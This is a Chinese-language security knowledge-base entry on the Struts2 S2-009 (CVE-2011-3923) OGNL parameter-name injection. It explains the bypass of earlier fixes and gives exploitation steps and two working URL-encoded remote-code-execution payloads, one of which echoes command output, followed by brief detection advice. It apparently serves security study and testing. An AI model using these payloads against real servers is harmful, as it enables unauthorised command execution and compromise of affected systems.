---
id: web-java-framework-struts2-s2-009-param-name-ognl-bypass-rce
title: 'Struts2 S2-009（CVE-2011-3923）：参数名注入 OGNL，用 `z[(name)(''meh'')]` 二次取参数值绕过 S2-005 对 # 与反斜线的封堵'
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-s2-009-param-name-ognl-bypass
tags:
- java
- struts2
- ognl
- rce
- param-name
- cve-2011-3923
- parameter-interceptor
cve:
- CVE-2011-3923
severity: critical
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
affected_versions: 2.1.0 - 2.3.1.1
verification:
  verified_by: V1341
  verified_at: '2026-12-17T02:07:33+08:00'
  notes: '已对照原文全文与图 13 核对：影响版本 2.1.0 - 2.3.1.1、无回显/有回显两条 PoC 与原文及截图一致；已修正正文 S2-005 编码绕过表述为 \u0023 或 \43（与原文一致）；标题含 # 且 YAML 合法完整'
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-009-param-name-ognl-bypass-rce/
draft: false
kb_aliases:
- S2-009
- CVE-2011-3923
- Struts2 参数名 OGNL 注入
- z[(name)('meh')]
- ParameterInterceptor 绕过
- S2-005 绕过
---

## 一句话结论

S2-009 是 S2-003/S2-005 同一套参数名 OGNL 注入的延续：官方先禁 `#`（S2-005 用 `\u0023` 或 `\43` 编码绕过）、又禁 `\` 等特殊字符后，可以把 OGNL 表达式放进 action 已接受的参数（如 `name`）进入 OGNL 上下文，再以 `z[(name)('meh')]` 这类参数名让框架对参数值二次求值，从而执行命令（前台 `/ajax/example5` 即可利用）。

## 原理

- 漏洞成因（原文）：这个漏洞跟 S2-003、S2-005 属于一套的。Struts2 对 S2-003 的修复是禁止 `#` 号，S2-005 通过 `\u0023` 或 `\43` 编码绕过；官方对 S2-005 的修复又禁止 `\` 等特殊符号，使用户不能提交反斜线。
- 但若当前 action 接受了某个参数（原文 `example`/`name`），该参数的值会进入 OGNL 上下文；于是可以把 OGNL 表达式放在该参数中，再用 `/HelloWorld.action?example=<OGNL statement>&(example)('xxx')=1` 的方式执行它，绕过官方对 `#`、`\` 的防御。
- 原文 PoC 形态：`?name=<OGNL>...&z[(name)('meh')]=true` —— 参数名 `z[(name)('meh')]` 里的 `(name)('meh')` 取 name 参数的值作为表达式求值。
- 表达式内需先 `#context["xwork.MethodAccessor.denyMethodExecution"]=new java.lang.Boolean(false)`、`#_memberAccess["allowStaticMethodAccess"]=true`，再 `@java.lang.Runtime@getRuntime().exec(...)`；要回显用 BufferedReader 读输出并 `@org.apache.struts2.ServletActionContext@getResponse().getWriter()` 写回。
- 影响版本（原文）：2.1.0 - 2.3.1.1。

## 触发条件

- Struts2 2.1.0 - 2.3.1.1。
- action 接收至少一个用户参数（使其值进入 OGNL 上下文），且可提交形如 `z[(name)('meh')]=true` 的参数名。
- WAF 未拦截括号/方括号形式的参数名。

## 利用步骤

1. 找接收参数的 action（原文 `/ajax/example5.action?age=12313`）。
2. 把 OGNL 放 `name`，并附加 `z[(name)('meh')]=true` 触发对参数值的求值。
3. 无回显用 `touch /tmp/success` 验证；有回显用 BufferedReader + response writer。

## PoC

无回显（原文）：

```text
/ajax/example5?age=12313&name=%28%23context[%22xwork.MethodAccessor.denyMethodExecution%22]%3D+new+java.lang.Boolean%28false%29,%20%23_memberAccess[%22allowStaticMethodAccess%22]%3d+new+java.lang.Boolean%28true%29,%20@java.lang.Runtime@getRuntime%28%29.exec%28%27touch%20/tmp/success%27%29%29%28meh%29&z[%28name%29%28%27meh%27%29]=true
```

有回显（原文）：

```text
/ajax/example5.action?age=12313&name=(%23context[%22xwork.MethodAccessor.denyMethodExecution%22]=+new+java.lang.Boolean(false),+%23_memberAccess[%22allowStaticMethodAccess%22]=true,+%23a=@java.lang.Runtime@getRuntime().exec(%27ls%27).getInputStream(),%23b=new+java.io.InputStreamReader(%23a),%23c=new+java.io.BufferedReader(%23b),%23d=new+char[51020],%23c.read(%23d),%23kxlzx=@org.apache.struts2.ServletActionContext@getResponse().getWriter(),%23kxlzx.println(%23d),%23kxlzx.close())(meh)&z[(name)(%27meh%27)]
```

原文未在本库环境复跑。

## 变体与关联

- 同源三代：[[web-java-framework-struts2-s2-003-unicode-hash-param-name-ognl-rce]]（S2-003）、[[web-java-framework-struts2-s2-005-memberaccess-allowstatic-bypass]]（S2-005）、[[web-java-framework-struts2-s2-007-conversion-error-override-ognl-rce]]。
- CVE 公开映射：S2-009 = CVE-2011-3923（原文未写 CVE，按公告映射）。
- 边界：版本超出 2.1.0 - 2.3.1.1 不成立；参数名被严格过滤时不成立。

## 检测与防御

- 升级 Struts2 到修复 S2-009 的版本。
- 检测：参数名含 `(`、`)`、`[`、`]`、`%23`、`#` 等异常字符；参数值含 `allowStaticMethodAccess`、`Runtime` 等 OGNL 特征。
